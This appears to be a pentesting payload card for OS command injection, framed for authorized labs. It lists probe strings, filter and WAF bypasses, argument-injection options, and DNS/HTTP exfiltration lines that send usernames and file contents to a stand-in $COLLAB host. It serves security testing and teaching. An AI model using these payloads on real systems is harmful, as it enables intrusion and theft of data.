# Payload Card — OS Command Injection

> **Use with:** [vulns/09-command-injection.md](../vulns/09-command-injection.md) · [vulns/10-ssti.md](../vulns/10-ssti.md) · [chains/04-lfi-to-rce.md](../chains/04-lfi-to-rce.md) · **Safety:** Command injection gives OS-level access. Use benign marker commands (`id`, `whoami`, `hostname`, `echo marker`) or your own `$COLLAB` callback first; no destructive commands, no reverse shells on production, no persistence, no reading real user data/secrets beyond minimal proof; only in labs/explicit scope. Avoid raw exec/webshell strings that AV quarantines — use quotes, base64 generation, or benign markers.

---

## 0. Quick workflow

```text
1. Find sinks: ping/traceroute/dig/nslookup tools, file conversion (ImageMagick/FFmpeg/LibreOffice), 
   backup/archive, git/svn operations, PDF/report generators, network diagnostics, DNS lookups, curl/wget fetch, 
   system info, text processing (grep/sed/awk), package managers, CI/CD params, cron job parameters, 
   webhook URL fetchers, email senders (sendmail), document preview, font/image metadata, "run test" features, 
   filename handling, environment variable expansion, log rotation/compression features
2. Baseline: normal value works; append harmless metacharacters and time-based probes:
   ; sleep 3 / && sleep 3 / | sleep 3 / $(sleep 3) / `sleep 3`
   Windows: & timeout /T 3 / ping -n 3 127.0.0.1 / %COMSPEC%
3. Classify: reflected output, error-based, time-based (blind), OOB (curl/wget/nslookup to $COLLAB)
4. Determine context: shell sh/bash/cmd/powershell, inside quotes or unquoted argument, escaping/filter/WAF
5. Minimal proof: id/whoami/hostname or callback; file read harmless (/etc/hostname); no persistence
6. Chain: credentials/config from env/files, SSRF, escalation; report
```

---

## 1. Detection probes

### Linux (POSIX shell)

```text
; sleep 3
&& sleep 3
|| sleep 3
| sleep 3
& sleep 3
$(sleep 3)
`sleep 3`
$(sleep 3)
; ping -c 3 127.0.0.1
&& ping -c 3 127.0.0.1
; curl http://$COLLAB/ci
; wget -qO- http://$COLLAB/ci
; nslookup $COLLAB
; host $COLLAB
; dig $COLLAB
```

### Windows (cmd.exe)

```text
& timeout /T 3
&& timeout /T 3
| timeout /T 3
|| timeout /T 3
& ping -n 3 127.0.0.1
& ping -n 3 $COLLAB
%COMSPEC% /c timeout /T 3
```

### Windows PowerShell

```text
; Start-Sleep -Seconds 3
& ping -n 3 127.0.0.1
$(Start-Sleep -Seconds 3)
```

**Time-based test cautions:** measure baseline response time first; a single delay of ~3s is enough; avoid high `sleep`/loop values (DoS). If WAF/rate-limits, use encoding/newline variants instead of repeated probes.

**Context probes:**

```text
;id
|id
&&id
||id
$(id)
`id`
';id;'
";id;"
' && id && '
' | id
' $(id) '
" ; id ; "
%0a id
%0aid
```

If output reflected, `id`/`whoami` works directly. If app runs command like `ping -c 1 <input>`, inject `; id` → command line becomes `ping -c 1 ; id`. If app wraps input in quotes (`ping -c 1 "INPUT"`), close quote: `"; id; #` (sh) or `" & id & rem`/`" & id &"` (cmd). If input is inside single quotes: `'; id; #` or `' && id && '`.

---

## 2. Shell metacharacters and syntax cheat sheet

| Purpose | Linux sh/bash | Windows cmd.exe | PowerShell |
|---|---|---|---|
| Run sequentially | `; cmd` or `%0a cmd` | `& cmd` | `; cmd` |
| Run if previous succeeds | `&& cmd` | `&& cmd` | `&& cmd` / `-and` (expression) |
| Run if previous fails | `\|\| cmd` | `\|\| cmd` | `\|\| cmd` |
| Pipe | `\| cmd` | `\| cmd` | `\| cmd` |
| Command substitution | `$(cmd)`, `` `cmd` `` | (for /f loops; `%var%`), PowerShell `$(cmd)` | `$(cmd)`, `& {cmd}`, `(cmd)` |
| Subshell/background | `(cmd)`, `cmd &` | `start /b cmd` | `Start-Process` |
| Newline injection | `%0a`, `%0d%0a` | `%0d%0a` (often acts as separator) | `` `n `` (`%0a`) |
| Comment out rest (sh) | `#` | `rem ` or `::` | `#` |
| Escape spaces | `${IFS}`, `$IFS$9`, `<`, `%09` (tab), `{cmd,args}` brace expansion | quotes `" "`; comma as separator for some commands; `%20` is not a cmd separator | backtick/quote |
| Wildcard characters | `?`, `*` | `%var:~start,len%` substrings | `?`, `*` |
| Env vars | `$PATH`, `${PATH}`, `$HOME` | `%PATH%`, `!PATH!` (delayed expansion) | `$env:PATH` |
| File read | `cat /etc/hostname`, `head`, `base64` | `type C:\Windows\win.ini`, `more` | `Get-Content` |
| OOB HTTP | `curl`, `wget`, `busybox wget` | `curl.exe`, `certutil -urlcache -f http://...`, `powershell -c iwr ...` | `Invoke-WebRequest`/`iwr`, `Invoke-RestMethod` |
| OOB DNS | `nslookup`, `dig`, `host`, `getent hosts` | `nslookup`, `ping -n 1 host` | `Resolve-DnsName`, `nslookup` |
| Blind exfil (DNS) | `nslookup $(cat /etc/hostname | base64).$COLLAB` | `nslookup %USERNAME%.$COLLAB` | `Resolve-DnsName "$env:USERNAME.$COLLAB"` |
| Base64 decode→sh | `echo aWQ= \| base64 -d \| sh` | `powershell -EncodedCommand <utf16le-b64>` | `[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('...')) \| iex` |

---

## 3. Bypass filters and WAFs

### 3.1 Spaces and separators blocked

```text
${IFS}id
$IFS$9id                    ($IFS expands to whitespace; $9 is an empty positional parameter that terminates the variable name, e.g. `cat$IFS$9/etc/passwd`)
cat${IFS}/etc/passwd
cat%09/etc/passwd           (tab as separator)
cat</etc/passwd
{cat,/etc/passwd}
cat$'\x20'/etc/passwd
```

```powershell
# PowerShell space bypass: call operator + script block needs no spaces
&{whoami}
```

```cmd
:: cmd.exe space alternatives
ping -n 1 127.0.0.1&dir
type"C:\Windows\win.ini"
whoami&whoami
```

### 3.2 Keyword filters (`cat`, `id`, `whoami`, `curl`, `wget`, `ls`, `;`, `&&`, etc.)

```text
# Command name construction
c'a't /etc/hostname          (quotes inside word)
c"a"t /etc/hostname
c\at /etc/hostname           (backslash escape)
/bin/ca? /etc/hostname       (wildcards)
/???/c?t /etc/passwd
$(printf '\x69\x64')         (printf hex → id; command substitution executes output)
`printf '\151\144'`          (octal)
echo aWQ= | base64 -d | sh   (base64 pipeline; note `|` itself may be filtered too)
X=$'id';$X                   (variable assignment with ANSI-C quoting; requires separator)
a=i;b=d;$a$b                 (build id from variables)
```

```text
# Wildcards / alternate binaries (path globs must match exactly one existing file)
/???/???/c?rl                -> /usr/bin/curl
/???/???/w???                -> /usr/bin/wget
/bin/c?t                     -> /bin/cat
/?i?/i?                      -> /bin/id
# Note: PATH lookup does not expand wildcards; use an absolute or relative path glob.
# `i?` only matches `id` if a file named `id` exists in the current directory.
```

```cmd
:: Windows cmd keyword/space tricks
who^ami                      :: caret is stripped, cmd runs whoami
set a=who&& set b=ami&& call %a%%b%
%ComSpec% /c whoami
powershell -c "..."          :: only if powershell is reachable/allowed
```

### 3.3 Quotes / escaping contexts

```text
# Inside double quotes: close with "
"; id; #
"; id; "
$(id)              (may work inside double quotes without closing: "ping $(id)" executes command substitution)
`id`               (backticks work inside double quotes)
# Inside single quotes: close with '
'; id; #
' && id && '
' | id | '
# Inside single quotes backslash doesn't escape in sh; cannot use $()/`` until quote closed.
# Windows cmd inside quotes: " & whoami & "
# Escaped quotes/backslashes: try \, \\, \" combos; test lab.
```

### 3.4 Blocked metacharacters (semicolon/pipe/backticks/$())

- Try all separators: `;`, `|`, `||`, `&&`, `&`, newline `%0a`, `%0d%0a`, `$(...)`, backticks, and `||` after a forced error. Bash process substitution feeds a command's output as a file path to another command (`cat <(id)` prints `id` output via `cat`), so it is useful only when a file-reading binary is involved.
- URL-encoded/double-encoded versions; different Content-Type (form vs JSON vs multipart) to bypass WAF body normalization; HTTP parameter pollution; multipart filename injection.
- Argument injection where metacharacters unavailable: command options that execute/read/write (see §5).
- Newline injection in `mail`/`sendmail` headers and option injection with `-C`/`-X` (lab only).
- Shellshock (old bash CGI): `User-Agent: () { :;}; /bin/id` (historical; labs only).

### 3.5 Encoding and obfuscation

```text
# URL / double URL
%3b%20id
%253b%2520id
# Unicode/overlong (parser-dependent)
%ef%bc%9b (fullwidth semicolon; usually not interpreted by shell, but WAF vs app normalization may differ)
# Base64 command
echo aWQ= | base64 -d | sh
sh -c "$(echo aWQ= | base64 -d)"
# Hex/printf
$(printf 'id')
$(printf '\x69\x64')
# Variable/string concat
a=id;$a
s=id;${s}
# PowerShell encoded command (UTF-16LE base64)
powershell -EncodedCommand aQBkAA==     # "id" in UTF-16LE base64
```

### 3.6 Blind/OOB exfil techniques (authorized scope, minimal)

```text
# DNS (avoid special chars; base64/hostname chunk; use xxd/od)
nslookup $(whoami).$COLLAB
ping -c 1 $(hostname).$COLLAB
nslookup $(cat /etc/hostname | base64 | tr -d '=\n').$COLLAB
# HTTP
curl http://$COLLAB/$(whoami)
wget -qO- http://$COLLAB/?d=$(id | base64 | tr -d '\n')
# Windows
certutil -urlcache -f http://$COLLAB/x.txt C:\temp\x.txt
nslookup %USERNAME%.$COLLAB
ping -n 1 %USERNAME%.$COLLAB
powershell -c "iwr http://$COLLAB/$env:USERNAME"
# Timing for bit extraction (avoid excessive requests; few probes on own/lab only)
if [ $(id -u) -eq 0 ]; then sleep 2; fi
```

Caveats: DNS labels max 63 chars, total name 253; base64 has `+/=` (invalid in hostnames; use `base64 | tr '+/' '-_' | tr -d '='` or hex `xxd -p`); shell special chars in URL need encoding; app may truncate input.

---

## 4. Sink-specific quick notes

- **Ping/network tools:** `ping -c 1 <input>`, `nslookup <input>`, `traceroute <input>` — classic injection; try `;id`, `&&id`, `$(id)`, `|id`, newline. Options can also be injected after the address: `nslookup` accepts `-port`, `dig` accepts many options. Avoid DoS flags such as `ping -f`.
- **ImageMagick / Ghostscript / FFmpeg / LibreOffice:** version-dependent command/SSRF/file read via crafted files or filenames; delegate policies (`policy.xml`, `delegates.xml`) and unpatched Ghostscript/ImageMagick versions are the usual culprits. See [vulns/11-file-upload.md](../vulns/11-file-upload.md) and [chains/05-upload-to-rce.md](../chains/05-upload-to-rce.md).
- **Archive/backup (tar/zip):** `tar` option injection through user-controlled filenames or arguments (`--checkpoint-action=exec=...`, `--to-command=cmd`, `--use-compress-program=cmd`), especially in backup/extract features.
- **Git operations:** a user-controlled repo URL or branch starting with `-` becomes option injection (`--upload-pack=cmd`). The `ext::sh -c ...` remote helper is disabled by default (`protocol.ext.allow=never`) and works only if explicitly enabled. Submodule URLs are another vector; test in a lab.
- **curl/wget fetch features:** URL input starting with `-` → option injection (`-o`, `--config`, `-K /path` → write/read files; `file://` read; `--output` to webroot); `gopher://`, `dict://`; only in scope.
- **Sendmail/mail:** option injection with `-C file` and `-X logfile`; an address starting with `|command` can trigger pipe aliases in some sendmail configurations; `-t` header injection; test in a lab.
- **Text processing (grep/sed/awk/find):** `find -exec` when arguments are user-controlled; GNU sed `s/a/b/e` executes the pattern space; `awk` `system()` when the user controls the awk program; `rsync -e` option injection.
- **Node/Python child_process:** `exec` runs through a shell → metacharacters work; `execFile`/`spawn` without a shell → argument injection only. Look for dangerous options accepted by the called binary (`git`, `tar`, `curl`, `convert`, `ffmpeg`, `nmap --script`, `python -c`).
- **CI/CD/build tools:** user-controlled branch/PR names, commit messages, or flags interpolated into scripts; command injection in build steps; supply chain; only in authorized scope.
- **Template engines** calling shell commands with unescaped variables (SSTI → command injection) — see [payloads/ssti.md](ssti.md).

---

## 5. Argument injection (no shell metacharacters)

When input is passed as an argument array to a program, metacharacters don't execute, but **options** can cause code execution/file read/write:

```text
# git
git clone --upload-pack="sh -c 'id'" https://example.invalid/repo.git   (lab; use a repo/URL you control)
--upload-pack=... / --config=core.sshCommand=...
ext::sh -c id                                    (git protocol ext; disabled by default; lab)
# tar
--checkpoint=1 --checkpoint-action=exec=sh ...   (options injected via filenames/args)
--to-command=cmd
--use-compress-program=cmd
# curl
-K /path/to/config      (read config from file; can specify output/url; lab)
-o /var/www/html/x.php
--data-binary @/etc/passwd
# rsync
-e "sh -c id"           (-e/--rsh option injection)
# ssh
-o ProxyCommand=...     (if user controls ssh args; lab)
# find
-exec id \;             (if args injected)
# python
-c "code"               (if options injected)
# node
-e "code"
# ImageMagick convert
delegate policy and filename handling vary by version; inspect delegates.xml and test in a lab
# ffmpeg
-protocol_whitelist / concat demuxer and HLS/SSRF inputs; RCE is historical and version-specific
```

Always test in labs; proof with harmless marker (`id` output/callback) only in authorized scope.

---

## 6. Proving impact safely

- **Command injection confirmed:** benign command output (`uid=...` for `id`, `hostname`, `echo marker-7f3a`) in response, or time delay, or OOB callback to `$COLLAB` (DNS/HTTP). Show raw request/response and exact injected parameter.
- **Context/root cause:** command constructed (`ping -c 1 <input>`, shell metacharacter works; quote context), OS/shell, user privileges (`id`/`whoami`), container vs host hints (don't pivot without scope).
- **Minimal read if needed:** `/etc/hostname`, `hostname`, env var names only (redact values), app config names; don't dump secrets/PII.
- **RCE escalation only in explicit scope/lab:** no reverse shells, no cron/authorized_keys/webshell persistence, no user creation; clean up any files written; benign marker proof is enough for critical severity.
- **Blind command injection:** callback/timing evidence; note command executed as server user; avoid heavy loops; confirm repeatability with 2 tries max; report medium/high/critical depending on context.
- **Report fix:** avoid shell entirely (argument arrays + allowlist), use safe APIs/libs for network/file ops, strict input validation (IP/hostname/domain parsing), least-privilege process user, sandbox/container, EDR/WAF not primary.

---

## 7. Tooling and references

- [vulns/09-command-injection.md](../vulns/09-command-injection.md) — full methodology, blind techniques, filter bypasses, remediation
- [vulns/10-ssti.md](../vulns/10-ssti.md), [chains/04-lfi-to-rce.md](../chains/04-lfi-to-rce.md), [chains/05-upload-to-rce.md](../chains/05-upload-to-rce.md), [payloads/ssti.md](ssti.md)
- PortSwigger Web Security Academy OS command injection labs (simple, blind time-based, blind output redirection, blind OOB); PayloadsAllTheThings — Command Injection, Argument Injection; HackTricks Command Injection; OWASP Command Injection Prevention; CWE-78, CWE-88 (argument injection), CWE-77.
- `commix` (exploitation tool; use in labs/authorized scope only; manual benign probes preferred), Burp Collaborator/Interactsh for OOB.
- GTFOBins (Linux binary abuse options), LOLBAS (Windows), research on argument injection (git/tar/curl).
- Labs: PortSwigger, DVWA Command Injection, Juice Shop, HackTheBox/TryHackMe.
